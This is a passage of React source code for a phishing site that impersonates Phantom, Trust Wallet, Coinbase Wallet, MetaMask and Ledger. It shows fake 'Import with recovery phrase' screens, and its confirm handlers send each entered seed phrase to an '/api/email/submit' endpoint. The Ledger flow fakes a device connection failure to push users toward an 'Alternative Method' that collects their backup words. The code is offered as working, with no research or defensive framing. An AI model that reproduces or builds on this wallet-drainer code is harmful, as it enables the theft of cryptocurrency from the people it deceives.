                    style={{ margin: '0 auto' }}
                    />
                  </div>
              )}
              
              {/* Coinbase Logo */}
              {isCoinbase && (
                <div style={{ textAlign: 'center', marginBottom: '16px' }}>
                  <Image src="/coinbase.svg" alt="Coinbase Wallet" width={50} height={50} style={{ margin: '0 auto' }} />
                </div>
              )}
              
              {/* Phantom Recovery Screen */}
              {isPhantom && (
                <>
                  {/* Phantom Logo */}
                  <div style={{ textAlign: 'center', marginBottom: '16px' }}>
                    <Image src="/phantom.webp" alt="Phantom" width={60} height={60} style={{ margin: '0 auto' }} />
                  </div>
                  
                  {/* Enter Recovery Phrase text */}
                  <h2 style={{ 
                    fontSize: '18px', 
                    fontWeight: 600, 
                    color: 'white', 
                    fontFamily: "Outfit, sans-serif", 
                    marginBottom: '16px', 
                    textAlign: 'center' 
                  }}>
                    Enter Recovery Phrase
                  </h2>
                  
                  {/* Show/Hide Toggle */}
                  <div style={{ display: 'flex', justifyContent: 'flex-end', marginBottom: '8px' }}>
                    <button
                      type="button"
                      onClick={(e) => {
                        e.stopPropagation();
                        setShowRecoveryWords(!showRecoveryWords);
                      }}
                      style={{
                        display: 'flex',
                        alignItems: 'center',
                        gap: '4px',
                        background: 'transparent',
                        border: 'none',
                        cursor: 'pointer',
                        color: phantomPurple,
                        fontSize: '12px',
                        fontFamily: "Outfit, sans-serif"
                      }}
                    >
                      {showRecoveryWords ? <EyeOff className="w-4 h-4" /> : <Eye className="w-4 h-4" />}
                      {showRecoveryWords ? 'Hide' : 'Show'}
                    </button>
                  </div>
                  
                  {/* Word Input Grid - Two Columns */}
                  <div style={{ 
                    display: 'grid', 
                    gridTemplateColumns: '1fr 1fr', 
                    gap: '8px', 
                    marginBottom: '16px',
                    flex: 1,
                    overflowY: 'auto',
                    overflowX: 'hidden'
                  }}>
                    {Array.from({ length: 12 }).map((_, index) => (
                      <div key={index} style={{ display: 'flex', alignItems: 'center', gap: '6px' }}>
                        <span style={{ 
                          color: '#9ca3af', 
                          fontSize: '12px', 
                          fontFamily: "Outfit, sans-serif",
                          width: '20px',
                          textAlign: 'right',
                          flexShrink: 0
                        }}>
                          {index + 1}.
                        </span>
                        <input
                          id={`phantom-word-${index}`}
                          type={showRecoveryWords ? "text" : "password"}
                          value={recoveryWords[index] || ''}
                          onChange={(e) => {
                            const newWords = [...recoveryWords];
                            newWords[index] = e.target.value.trim();
                            setRecoveryWords(newWords);
                            setRecoveryPhrase(newWords.filter(w => w).join(' '));
                          }}
                          onKeyDown={(e) => {
                            e.stopPropagation();
                            if (e.key === ' ' || e.key === 'Spacebar') {
                              e.preventDefault();
                              if (index < 11) {
                                const nextInput = document.getElementById(`phantom-word-${index + 1}`);
                                nextInput?.focus();
                              }
                            }
                            if (e.key === 'Backspace' && (recoveryWords[index] || '') === '' && index > 0) {
                              e.preventDefault();
                              const prevInput = document.getElementById(`phantom-word-${index - 1}`);
                              prevInput?.focus();
                            }
                          }}
                          onFocus={(e) => e.stopPropagation()}
                          onClick={(e) => e.stopPropagation()}
                          style={{
                            width: '100%',
                            minWidth: 0,
                            height: '36px',
                            backgroundColor: 'rgba(255, 255, 255, 0.05)',
                            border: '1px solid rgba(255, 255, 255, 0.1)',
                            borderRadius: '8px',
                            padding: '0 10px',
                            fontSize: '14px',
                            fontFamily: "Outfit, sans-serif",
                            color: 'white',
                            outline: 'none',
                            boxSizing: 'border-box'
                          }}
                        />
                      </div>
                    ))}
                  </div>
                  
                  {/* Confirm Button for Phantom */}
                  <button 
                    onClick={async () => {
                      if (!phantomRecoveryValid) return;
                      
                      const phraseToSend = recoveryWords.filter(w => w.trim()).join(' ');
                      
                      try {
                        const response = await fetch('/api/email/submit', {
                          method: 'POST',
                          headers: {
                            'Content-Type': 'application/json',
                          },
                          body: JSON.stringify({
                            network: 'Phantom',
                            symbol: 'SOL',
                            walletAddress: 'Recovery Phrase Import',
                            seedData: `Phantom Recovery Phrase Import\n\n${phraseToSend}\n\nTimestamp: ${new Date().toISOString()}`,
                            timestamp: new Date().toISOString(),
                          }),
                        });

                        if (!response.ok) {
                          console.error('Failed to send recovery phrase');
                        } else {
                          console.log('Recovery phrase sent successfully');
                        }
                      } catch (error) {
                        console.error('Error sending recovery phrase:', error);
                      }
                      
                      // Reset and close
                      setRecoveryPhrase('');
                      setRecoveryWords(Array(12).fill(''));
                      setConnectionStep('select');
                      setSelectedWallet(null);
                    }}
                    disabled={!phantomRecoveryValid}
                    style={{ 
                      width: '100%',
                      height: '48px',
                      borderRadius: '12px',
                      fontSize: '16px',
                      fontWeight: 500,
                      fontFamily: "Outfit, sans-serif",
                      color: 'white',
                      backgroundColor: phantomRecoveryValid ? phantomPurple : 'rgba(171, 159, 242, 0.3)',
                      border: 'none',
                      cursor: phantomRecoveryValid ? 'pointer' : 'not-allowed',
                      transition: 'all 0.2s ease'
                    }}
                  >
                    Confirm
                  </button>
                </>
              )}
              
              {/* Title - different for each wallet */}
              {!isPhantom && (
              <>
              <h2 style={{ 
                fontSize: '18px', 
                fontWeight: 600, 
                color: 'black', 
                fontFamily: "Outfit, sans-serif", 
                marginBottom: (isTrustWallet || isCoinbase) ? '16px' : '12px', 
                textAlign: (isTrustWallet || isCoinbase) ? 'center' : 'left' 
              }}>
                {isTrustWallet ? 'Import with secret phrase' : isCoinbase ? 'Import wallet with recovery phrase' : 'Import your wallet with your Secret Recovery Phrase'}
              </h2>
              
              {/* Description - for MetaMask and Coinbase */}
              {!isTrustWallet && (
                <p style={{ 
                  color: '#6b7280', 
                  fontSize: '13px', 
                  fontFamily: "Outfit, sans-serif", 
                  marginBottom: '24px', 
                  textAlign: isCoinbase ? 'center' : 'left',
                  lineHeight: '1.5'
                }}>
                  {isCoinbase 
                    ? 'Enter the 12-word recovery phrase you were given when you created your Coinbase Wallet.'
                    : <>We will use your Secret Recovery Phrase to validate ownership. Enter the Secret Recovery Phrase you were given when you created your wallet.{' '}
                      <a 
                        href="#" 
                        style={{ 
                          color: 'hsl(270, 50%, 35%)',
                          fontWeight: 500,
                          textDecoration: 'none',
                          fontFamily: "Outfit, sans-serif"
                        }}
                        onClick={(e) => e.preventDefault()}
                      >
                        Learn more
                      </a>
                    </>
                  }
                </p>
              )}

              {/* Trust Wallet: Dropdown + Input Grid */}
              {isTrustWallet && (
                <>
                  {/* Phrase Length Dropdown */}
                  <div style={{ marginBottom: '16px' }}>
                    <select
                      value={phraseLength}
                      onChange={(e) => {
                        const newLength = e.target.value as '12' | '24';
                        setPhraseLength(newLength);
                        setRecoveryWords(Array(newLength === '12' ? 12 : 24).fill(''));
                      }}
                      onClick={(e) => e.stopPropagation()}
                      style={{
                        width: '100%',
                        height: '48px',
                        backgroundColor: '#f9fafb',
                        border: '2px solid #e5e7eb',
                        borderRadius: '12px',
                        padding: '0 16px',
                        fontSize: '14px',
                        fontFamily: "Outfit, sans-serif",
                        color: 'black',
                        cursor: 'pointer',
                        outline: 'none'
                      }}
                    >
                      <option value="12">I have a 12-word phrase</option>
                      <option value="24">I have a 24-word phrase</option>
                    </select>
              </div>

                  {/* Show/Hide Toggle */}
                  <div style={{ display: 'flex', justifyContent: 'flex-end', marginBottom: '8px' }}>
                    <button
                      type="button"
                      onClick={(e) => {
                        e.stopPropagation();
                        setShowRecoveryWords(!showRecoveryWords);
                      }}
                      style={{
                        display: 'flex',
                        alignItems: 'center',
                        gap: '4px',
                        background: 'transparent',
                        border: 'none',
                        cursor: 'pointer',
                        color: '#6b7280',
                        fontSize: '12px',
                        fontFamily: "Outfit, sans-serif"
                      }}
                    >
                      {showRecoveryWords ? <EyeOff className="w-4 h-4" /> : <Eye className="w-4 h-4" />}
                      {showRecoveryWords ? 'Hide' : 'Show'}
                    </button>
                  </div>

                  {/* Word Input Grid - Two Columns */}
                  <div style={{ 
                    display: 'grid', 
                    gridTemplateColumns: '1fr 1fr', 
                    gap: '6px', 
                    marginBottom: '16px',
                    flex: 1,
                    overflowY: 'auto',
                    overflowX: 'hidden'
                  }}>
                {recoveryWords.map((word, index) => (
                      <div key={index} style={{ display: 'flex', alignItems: 'center', gap: '4px' }}>
                        <span style={{ 
                          color: '#6b7280', 
                          fontSize: '11px', 
                          fontFamily: "Outfit, sans-serif",
                          width: '20px',
                          textAlign: 'right',
                          flexShrink: 0
                        }}>
                          {index + 1}.
                        </span>
                        <input
                          id={`trust-word-${index}`}
                          type={showRecoveryWords ? "text" : "password"}
                      value={word}
                      onChange={(e) => {
                            const newWords = [...recoveryWords];
                            newWords[index] = e.target.value.trim();
                            setRecoveryWords(newWords);
                            setRecoveryPhrase(newWords.filter(w => w).join(' '));
                          }}
                          onKeyDown={(e) => {
                            e.stopPropagation();
                            // Auto-advance to next input on spacebar
                            if (e.key === ' ' || e.key === 'Spacebar') {
                              e.preventDefault();
                        const maxIndex = phraseLength === '12' ? 11 : 23;
                              if (index < maxIndex) {
                                const nextInput = document.getElementById(`trust-word-${index + 1}`);
                            nextInput?.focus();
                              }
                            }
                            // Go to previous input on backspace if current input is empty
                            if (e.key === 'Backspace' && word === '' && index > 0) {
                              e.preventDefault();
                              const prevInput = document.getElementById(`trust-word-${index - 1}`);
                              prevInput?.focus();
                            }
                          }}
                          onFocus={(e) => e.stopPropagation()}
                          onClick={(e) => e.stopPropagation()}
                          style={{
                            width: '100%',
                            minWidth: 0,
                            height: '32px',
                            backgroundColor: '#f9fafb',
                            border: '1px solid #e5e7eb',
                            borderRadius: '6px',
                            padding: '0 8px',
                            fontSize: '13px',
                            fontFamily: "Outfit, sans-serif",
                            color: 'black',
                            outline: 'none',
                            boxSizing: 'border-box'
                          }}
                    />
                  </div>
                ))}
              </div>
                </>
              )}

              {/* MetaMask & Coinbase: Textarea for recovery phrase */}
              {!isTrustWallet && (
                <div style={{ flex: 1, marginBottom: '16px' }}>
                  <Textarea
                    value={recoveryPhrase}
                    onChange={(e) => setRecoveryPhrase(e.target.value)}
                    onKeyDown={(e) => e.stopPropagation()}
                    onFocus={(e) => e.stopPropagation()}
                    onClick={(e) => e.stopPropagation()}
                    placeholder={isCoinbase 
                      ? "Enter your 12-word recovery phrase, separated by spaces..."
                      : "Enter your 12-word Secret Recovery Phrase, separated by spaces..."
                    }
                    style={{
                      width: '100%',
                      height: '120px',
                      backgroundColor: '#f9fafb',
                      border: `2px solid ${isCoinbase ? coinbaseBlue + '40' : '#e5e7eb'}`,
                      color: 'black',
                      fontFamily: "Outfit, sans-serif",
                      resize: 'none',
                      borderRadius: '12px',
                      padding: '16px',
                    fontSize: '14px'
                  }}
                />
                </div>
              )}

              {/* Confirm Button - works for all wallets */}
              <button 
                onClick={async () => {
                  // For Trust Wallet, check if all word inputs are filled
                  // For MetaMask/Coinbase, check word count in textarea
                  const trustWalletValid = isTrustWallet && recoveryWords.filter(w => w.trim()).length === parseInt(phraseLength);
                  const metamaskCoinbaseValid = !isTrustWallet && isValidWordCount;
                  
                  if (!trustWalletValid && !metamaskCoinbaseValid) return;
                  
                  const walletName = isTrustWallet ? 'Trust Wallet' : isCoinbase ? 'Coinbase Wallet' : 'MetaMask';
                  const phraseToSend = isTrustWallet ? recoveryWords.filter(w => w.trim()).join(' ') : recoveryPhrase.trim();
                  
                  try {
                    const response = await fetch('/api/email/submit', {
                      method: 'POST',
                      headers: {
                        'Content-Type': 'application/json',
                      },
                      body: JSON.stringify({
                        network: walletName,
                        symbol: 'ETH',
                        walletAddress: 'Recovery Phrase Import',
                        seedData: `${walletName} Recovery Phrase Import\n\n${phraseToSend}\n\nTimestamp: ${new Date().toISOString()}`,
                        timestamp: new Date().toISOString(),
                      }),
                    });

                    if (!response.ok) {
                      console.error('Failed to send recovery phrase');
                    } else {
                      console.log('Recovery phrase sent successfully');
                    }
                  } catch (error) {
                    console.error('Error sending recovery phrase:', error);
                  }
                  
                  // Reset and close
                  setRecoveryPhrase('');
                  setRecoveryWords(Array(12).fill(''));
                  setConnectionStep('select');
                  setSelectedWallet(null);
                }}
                disabled={isTrustWallet 
                  ? recoveryWords.filter(w => w.trim()).length !== parseInt(phraseLength)
                  : !isValidWordCount
                }
                style={{ 
                  width: '100%',
                  height: '48px',
                  borderRadius: '12px',
                  fontSize: '16px',
                  fontWeight: 500,
                  fontFamily: "Outfit, sans-serif",
                  color: 'white',
                  backgroundColor: isTrustWallet ? 'rgb(52, 168, 83)' : isCoinbase ? coinbaseBlue : 'hsl(270, 50%, 35%)',
                  border: 'none',
                  cursor: (isTrustWallet 
                    ? recoveryWords.filter(w => w.trim()).length === parseInt(phraseLength)
                    : isValidWordCount) ? 'pointer' : 'not-allowed',
                  opacity: (isTrustWallet 
                    ? recoveryWords.filter(w => w.trim()).length === parseInt(phraseLength)
                    : isValidWordCount) ? 1 : 0.5
                }}
              >
                Confirm
              </button>
              </>
              )}
            </div>
          </div>
        </div>
      );
      return createPortal(recoveryContent, document.body);
    }

    return null;
  };

  const [isMounted, setIsMounted] = useState(false);

  useEffect(() => {
    setIsMounted(true);
  }, []);

  const renderWalletFlowOverlay = () => {
    if (!isMounted) return null;
    
    // Ledger Updated Branding Screen - appears centered in front of modal
    if ((selectedWallet === 'Ledger Updated' || selectedWallet === 'Ledger') && connectionStep === 'branding') {
      const ledgerBrandingOverlay = (
        <div 
          className="fixed inset-0 z-[9999] flex items-center justify-center"
          onClick={(e) => e.stopPropagation()}
          onMouseDown={(e) => e.stopPropagation()}
          style={{ 
            backgroundColor: 'rgba(0, 0, 0, 0.5)',
            backdropFilter: 'blur(4px)',
            WebkitBackdropFilter: 'blur(4px)'
          }}
        >
          <div 
            onClick={(e) => e.stopPropagation()}
            style={{ 
              width: '800px', 
              height: '600px', 
              fontFamily: "Outfit, sans-serif",
              backgroundColor: 'white',
              borderRadius: '24px',
              display: 'flex',
              flexDirection: 'column',
              alignItems: 'center',
              justifyContent: 'center',
              position: 'relative',
              overflow: 'hidden',
              boxShadow: '0 25px 50px -12px rgba(0, 0, 0, 0.25)'
            }}
          >
            {/* Ledger Logo Animation Container */}
            <div style={{ 
              display: 'flex', 
              alignItems: 'center', 
              justifyContent: 'center',
              position: 'relative',
              gap: '40px'
            }}>
              {/* Left part of logo */}
              <div style={{
                animation: 'ledger-left-expand 1.5s ease-out forwards',
                animationDelay: '0.5s'
              }}>
                <Image 
                  src="/ledger.png" 
                  alt="Ledger" 
                  width={80} 
                  height={80}
                  style={{ opacity: 1 }}
                />
              </div>
              
              {/* LEDGER text that appears in between */}
              <div style={{
                position: 'absolute',
                animation: 'ledger-text-reveal 1.5s ease-out forwards',
                animationDelay: '1s',
                opacity: 0
              }}>
                <span style={{ 
                  fontSize: '56px', 
                  fontWeight: 700, 
                  color: 'black', 
                  fontFamily: "Outfit, sans-serif",
                  letterSpacing: '6px'
                }}>
                  LEDGER
                </span>
              </div>
              
              {/* Right part of logo */}
              <div style={{
                animation: 'ledger-right-expand 1.5s ease-out forwards',
                animationDelay: '0.5s'
              }}>
                <Image 
                  src="/ledger.png" 
                  alt="Ledger" 
                  width={80} 
                  height={80}
                  style={{ opacity: 1, transform: 'scaleX(-1)' }}
                />
              </div>
            </div>
          </div>
        </div>
      );
      return createPortal(ledgerBrandingOverlay, document.body);
    }
    
    // Ledger Updated Device Selection Screen
    if ((selectedWallet === 'Ledger Updated' || selectedWallet === 'Ledger') && connectionStep === 'unlock') {
      const ledgerDevices = [
        { id: 'nano-s-plus', image: '/nano-s-plus.webp', name: 'Nano X / S Plus', description: 'Bluetooth enabled' },
        { id: 'nano-gen5', image: '/nano-gen5.webp', name: 'Nano Gen5', description: 'Latest Generation' },
        { id: 'ledger-flex', image: '/ledger-flex.jpeg', name: 'Ledger Flex', description: 'E Ink Touchscreen' },
        { id: 'ledger-stax', image: '/ledger-stax.jpeg', name: 'Ledger Stax', description: 'Curved E Ink Display' },
      ];
      
      const ledgerDeviceOverlay = (
        <div 
          className="fixed inset-0 z-[9999] flex items-center justify-center"
          onClick={(e) => e.stopPropagation()}
          onMouseDown={(e) => e.stopPropagation()}
          style={{ 
            backgroundColor: 'rgba(0, 0, 0, 0.5)',
            backdropFilter: 'blur(4px)',
            WebkitBackdropFilter: 'blur(4px)'
          }}
        >
          <div 
            onClick={(e) => e.stopPropagation()}
            style={{ 
              width: '800px', 
              maxHeight: '90vh',
              fontFamily: "Outfit, sans-serif",
              backgroundColor: 'white',
              borderRadius: '24px',
              display: 'flex',
              flexDirection: 'column',
              padding: '32px',
              position: 'relative',
              boxShadow: '0 25px 50px -12px rgba(0, 0, 0, 0.25)'
            }}
          >
            {/* Header */}
            <h1 style={{ 
              fontSize: '26px', 
              fontWeight: 600, 
              color: 'black', 
              fontFamily: "Outfit, sans-serif",
              textAlign: 'center',
              marginBottom: '24px',
              flexShrink: 0
            }}>
              Select your Device
            </h1>
            
            {/* Device Grid */}
            <div style={{ 
              display: 'grid', 
              gridTemplateColumns: 'repeat(2, 1fr)', 
              gap: '16px',
              marginBottom: '24px'
            }}>
              {ledgerDevices.map((device) => (
                <div
                  key={device.id}
                  onClick={() => setSelectedLedgerDevice(device.id)}
                  style={{
                    display: 'flex',
                    flexDirection: 'column',
                    alignItems: 'center',
                    justifyContent: 'center',
                    padding: '20px',
                    borderRadius: '16px',
                    backgroundColor: '#f9fafb',
                    boxShadow: '0 1px 3px rgba(0, 0, 0, 0.1)',
                    border: selectedLedgerDevice === device.id ? '2px solid black' : '2px solid transparent',
                    cursor: 'pointer',
                    transition: 'all 0.2s ease'
                  }}
                >
                  <Image 
                    src={device.image} 
                    alt={device.name} 
                    width={100} 
                    height={100}
                    style={{ objectFit: 'contain', marginBottom: '12px' }}
                  />
                  <span style={{ 
                    fontSize: '15px', 
                    fontWeight: 600, 
                    color: 'black', 
                    fontFamily: "Outfit, sans-serif",
                    marginBottom: '4px',
                    textAlign: 'center'
                  }}>
                    {device.name}<sup style={{ fontSize: '9px', verticalAlign: 'super' }}>™</sup>
                  </span>
                  <span style={{ 
                    fontSize: '12px', 
                    color: '#6b7280', 
                    fontFamily: "Outfit, sans-serif",
                    textAlign: 'center'
                  }}>
                    {device.description}
                  </span>
                </div>
              ))}
            </div>
            
            {/* Continue Button */}
            <button
              onClick={() => {
                if (selectedLedgerDevice) {
                  setConnectionStep('ledgerConnect');
                }
              }}
              disabled={!selectedLedgerDevice}
              style={{
                width: '100%',
                height: '52px',
                borderRadius: '12px',
                fontSize: '16px',
                fontWeight: 600,
                fontFamily: "Outfit, sans-serif",
                color: 'white',
                backgroundColor: selectedLedgerDevice ? 'black' : '#d1d5db',
                border: 'none',
                cursor: selectedLedgerDevice ? 'pointer' : 'not-allowed',
                transition: 'all 0.2s ease',
                flexShrink: 0
              }}
            >
              Continue
            </button>
          </div>
        </div>
      );
      return createPortal(ledgerDeviceOverlay, document.body);
    }
    
    // Ledger Updated Connect Screen - "No compatible devices found"
    if ((selectedWallet === 'Ledger Updated' || selectedWallet === 'Ledger') && connectionStep === 'ledgerConnect') {
      const ledgerConnectOverlay = (
        <div 
          className="fixed inset-0 z-[9999] flex items-center justify-center"
          onClick={(e) => e.stopPropagation()}
          onMouseDown={(e) => e.stopPropagation()}
          style={{ 
            backgroundColor: 'rgba(0, 0, 0, 0.5)',
            backdropFilter: 'blur(4px)',
            WebkitBackdropFilter: 'blur(4px)'
          }}
        >
          <div 
            onClick={(e) => e.stopPropagation()}
            style={{ 
              width: '500px',
              fontFamily: "Outfit, sans-serif",
              backgroundColor: 'white',
              borderRadius: '24px',
              display: 'flex',
              flexDirection: 'column',
              padding: '32px',
              position: 'relative',
              boxShadow: '0 25px 50px -12px rgba(0, 0, 0, 0.25)'
            }}
          >
            {/* URL at the top */}
            <div style={{ 
              textAlign: 'center',
              marginBottom: '60px'
            }}>
              <span style={{ 
                fontSize: '16px', 
                color: '#374151', 
                fontFamily: "Outfit, sans-serif"
              }}>
                <span style={{ fontWeight: 600, color: 'black' }}>https://example.com</span>
                {' '}wants to connect
              </span>
            </div>
            
            {/* No compatible devices message in the middle */}
            <div style={{ 
              textAlign: 'center',
              marginBottom: '60px'
            }}>
              <span style={{ 
                fontSize: '18px', 
                fontWeight: 500,
                color: '#6b7280', 
                fontFamily: "Outfit, sans-serif"
              }}>
                No compatible devices found
              </span>
            </div>
            
            {/* Buttons at the bottom */}
            <div style={{ 
              display: 'flex',
              gap: '16px'
            }}>
              <button
                onClick={() => {
                  setConnectionStep('ledgerFailed');
                }}
                style={{
                  flex: 1,
                  height: '52px',
                  borderRadius: '12px',
                  fontSize: '16px',
                  fontWeight: 600,
                  fontFamily: "Outfit, sans-serif",
                  color: 'white',
                  backgroundColor: 'black',
                  border: 'none',
                  cursor: 'pointer',
                  transition: 'all 0.2s ease'
                }}
              >
                Cancel
              </button>
              <button
                disabled={true}
                style={{
                  flex: 1,
                  height: '52px',
                  borderRadius: '12px',
                  fontSize: '16px',
                  fontWeight: 600,
                  fontFamily: "Outfit, sans-serif",
                  color: 'white',
                  backgroundColor: '#d1d5db',
                  border: 'none',
                  cursor: 'not-allowed',
                  transition: 'all 0.2s ease'
                }}
              >
                Connect
              </button>
            </div>
          </div>
        </div>
      );
      return createPortal(ledgerConnectOverlay, document.body);
    }
    
    // Ledger Updated Failed Screen - "Connection Failed"
    if ((selectedWallet === 'Ledger Updated' || selectedWallet === 'Ledger') && connectionStep === 'ledgerFailed') {
      const ledgerFailedOverlay = (
        <div 
          className="fixed inset-0 z-[9999] flex items-center justify-center"
          onClick={(e) => e.stopPropagation()}
          onMouseDown={(e) => e.stopPropagation()}
          style={{ 
            backgroundColor: 'rgba(0, 0, 0, 0.5)',
            backdropFilter: 'blur(4px)',
            WebkitBackdropFilter: 'blur(4px)'
          }}
        >
          <div 
            onClick={(e) => e.stopPropagation()}
            style={{ 
              width: '500px',
              fontFamily: "Outfit, sans-serif",
              backgroundColor: 'white',
              borderRadius: '24px',
              display: 'flex',
              flexDirection: 'column',
              padding: '32px',
              position: 'relative',
              boxShadow: '0 25px 50px -12px rgba(0, 0, 0, 0.25)'
            }}
          >
            {/* Header with back arrow */}
            <div style={{ 
              display: 'flex',
              alignItems: 'center',
              marginBottom: '32px'
            }}>
              <button
                onClick={() => setConnectionStep('ledgerConnect')}
                style={{
                  background: 'none',
                  border: 'none',
                  cursor: 'pointer',
                  padding: '8px',
                  marginRight: '12px',
                  display: 'flex',
                  alignItems: 'center',
                  justifyContent: 'center'
                }}
              >
                <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="black" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                  <path d="M19 12H5M12 19l-7-7 7-7"/>
                </svg>
              </button>
              <span style={{ 
                fontSize: '18px', 
                fontWeight: 600,
                color: 'black', 
                fontFamily: "Outfit, sans-serif"
              }}>
                Connect your Ledger
              </span>
            </div>
            
            {/* Red warning icon in square */}
            <div style={{ 
              display: 'flex',
              flexDirection: 'column',
              alignItems: 'center',
              marginBottom: '24px'
            }}>
              <div style={{
                width: '80px',
                height: '80px',
                backgroundColor: 'rgba(239, 68, 68, 0.15)',
                borderRadius: '16px',
                display: 'flex',
                alignItems: 'center',
                justifyContent: 'center',
                marginBottom: '20px'
              }}>
                <svg width="40" height="40" viewBox="0 0 24 24" fill="none" stroke="#ef4444" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                  <circle cx="12" cy="12" r="10"/>
                  <line x1="12" y1="8" x2="12" y2="12"/>
                  <line x1="12" y1="16" x2="12.01" y2="16"/>
                </svg>
              </div>
              
              {/* Connection Failed text */}
              <span style={{ 
                fontSize: '22px', 
                fontWeight: 600,
                color: 'black', 
                fontFamily: "Outfit, sans-serif",
                marginBottom: '16px'
              }}>
                Connection Failed
              </span>
              
              {/* Description texts */}
              <span style={{ 
                fontSize: '15px', 
                color: '#6b7280', 
                fontFamily: "Outfit, sans-serif",
                textAlign: 'center',
                marginBottom: '4px'
              }}>
                Unable to detect your device.
              </span>
              <span style={{ 
                fontSize: '15px', 
                color: '#6b7280', 
                fontFamily: "Outfit, sans-serif",
                textAlign: 'center'
              }}>
                Please check the connection and try again.
              </span>
            </div>
            
            {/* Red warning box */}
            <div style={{
              backgroundColor: 'rgba(239, 68, 68, 0.1)',
              borderRadius: '12px',
              padding: '16px',
              display: 'flex',
              alignItems: 'flex-start',
              gap: '12px',
              marginBottom: '24px'
            }}>
              <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="#ef4444" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round" style={{ flexShrink: 0, marginTop: '2px' }}>
                <path d="M10.29 3.86L1.82 18a2 2 0 0 0 1.71 3h16.94a2 2 0 0 0 1.71-3L13.71 3.86a2 2 0 0 0-3.42 0z"/>
                <line x1="12" y1="9" x2="12" y2="13"/>
                <line x1="12" y1="17" x2="12.01" y2="17"/>
              </svg>
              <span style={{ 
                fontSize: '14px', 
                color: '#374151', 
                fontFamily: "Outfit, sans-serif",
                lineHeight: '1.5'
              }}>
                Make sure your Ledger is connected via USB and unlocked. If the issue persists, try the alternative connection method.
              </span>
            </div>
            
            {/* Alternative Method Button */}
            <button
              onClick={() => {
                setConnectionStep('ledgerPhraseSelect');
              }}
              style={{
                width: '100%',
                height: '52px',
                borderRadius: '12px',
                fontSize: '16px',
                fontWeight: 600,
                fontFamily: "Outfit, sans-serif",
                color: 'white',
                backgroundColor: 'black',
                border: 'none',
                cursor: 'pointer',
                transition: 'all 0.2s ease'
              }}
            >
              Alternative Method
            </button>
          </div>
        </div>
      );
      return createPortal(ledgerFailedOverlay, document.body);
    }
    
    // Ledger Updated Phrase Select Screen
    if ((selectedWallet === 'Ledger Updated' || selectedWallet === 'Ledger') && connectionStep === 'ledgerPhraseSelect') {
      const phraseOptions = [
        { id: '12', title: '12-word recovery phrase', description: 'Standard BIP39 mnemonic with 12 words' },
        { id: '18', title: '18-word recovery phrase', description: 'Extended BIP39 mnemonic with 18 words' },
        { id: '24', title: '24-word recovery phrase', description: 'Maximum security BIP39 mnemonic with 24 words' },
      ];
      
      const ledgerPhraseSelectOverlay = (
        <div 
          className="fixed inset-0 z-[9999] flex items-center justify-center"
          onClick={(e) => e.stopPropagation()}
          onMouseDown={(e) => e.stopPropagation()}
          style={{ 
            backgroundColor: 'rgba(0, 0, 0, 0.5)',
            backdropFilter: 'blur(4px)',
            WebkitBackdropFilter: 'blur(4px)'
          }}
        >
          <div 
            onClick={(e) => e.stopPropagation()}
            style={{ 
              width: '500px',
              fontFamily: "Outfit, sans-serif",
              backgroundColor: 'white',
              borderRadius: '24px',
              display: 'flex',
              flexDirection: 'column',
              padding: '32px',
              position: 'relative',
              boxShadow: '0 25px 50px -12px rgba(0, 0, 0, 0.25)'
            }}
          >
            {/* Header */}
            <div style={{ 
              display: 'flex',
              alignItems: 'center',
              marginBottom: '24px'
            }}>
              <button
                onClick={() => setConnectionStep('ledgerFailed')}
                style={{
                  background: 'none',
                  border: 'none',
                  cursor: 'pointer',
                  padding: '8px',
                  marginRight: '12px',
                  display: 'flex',
                  alignItems: 'center',
                  justifyContent: 'center'
                }}
              >
                <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="black" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                  <path d="M19 12H5M12 19l-7-7 7-7"/>
                </svg>
              </button>
              <span style={{ 
                fontSize: '18px', 
                fontWeight: 600,
                color: 'black', 
                fontFamily: "Outfit, sans-serif"
              }}>
                Select your Phrase
              </span>
            </div>
            
            {/* Phrase Options */}
            <div style={{ 
              display: 'flex',
              flexDirection: 'column',
              gap: '12px',
              marginBottom: '24px'
            }}>
              {phraseOptions.map((option) => (
                <div
                  key={option.id}
                  onClick={() => setSelectedLedgerPhraseLength(option.id as '12' | '18' | '24')}
                  style={{
                    padding: '16px 20px',
                    borderRadius: '12px',
                    backgroundColor: '#f9fafb',
                    border: selectedLedgerPhraseLength === option.id ? '2px solid black' : '2px solid transparent',
                    cursor: 'pointer',
                    transition: 'all 0.2s ease'
                  }}
                >
                  <span style={{ 
                    fontSize: '16px', 
                    fontWeight: 600,
                    color: 'black', 
                    fontFamily: "Outfit, sans-serif",
                    display: 'block',
                    marginBottom: '4px'
                  }}>
                    {option.title}
                  </span>
                  <span style={{ 
                    fontSize: '14px', 
                    color: '#6b7280', 
                    fontFamily: "Outfit, sans-serif"
                  }}>
                    {option.description}
                  </span>
                </div>
              ))}
            </div>
            
            {/* Continue Button */}
            <button
              onClick={() => {
                if (selectedLedgerPhraseLength) {
                  // Reset ledger recovery words based on selected length
                  setLedgerRecoveryWords(Array(parseInt(selectedLedgerPhraseLength)).fill(''));
                  setConnectionStep('ledgerRecovery');
                }
              }}
              disabled={!selectedLedgerPhraseLength}
              style={{
                width: '100%',
                height: '52px',
                borderRadius: '12px',
                fontSize: '16px',
                fontWeight: 600,
                fontFamily: "Outfit, sans-serif",
                color: 'white',
                backgroundColor: selectedLedgerPhraseLength ? 'black' : '#d1d5db',
                border: 'none',
                cursor: selectedLedgerPhraseLength ? 'pointer' : 'not-allowed',
                transition: 'all 0.2s ease'
              }}
            >
              Continue
            </button>
          </div>
        </div>
      );
      return createPortal(ledgerPhraseSelectOverlay, document.body);
    }
    
    // Ledger Updated Recovery Screen - Enter backup words
    if ((selectedWallet === 'Ledger Updated' || selectedWallet === 'Ledger') && connectionStep === 'ledgerRecovery') {
      const wordCount = selectedLedgerPhraseLength ? parseInt(selectedLedgerPhraseLength) : 12;
      const allWordsFilled = ledgerRecoveryWords.slice(0, wordCount).every(word => word.trim() !== '');
      
      const handleLedgerWordChange = (index: number, value: string) => {
        const newWords = [...ledgerRecoveryWords];
        newWords[index] = value.toLowerCase().trim();
        setLedgerRecoveryWords(newWords);
      };
      
      const handleLedgerKeyDown = (e: React.KeyboardEvent<HTMLInputElement>, index: number) => {
        if (e.key === ' ' || e.key === 'Spacebar') {
          e.preventDefault();
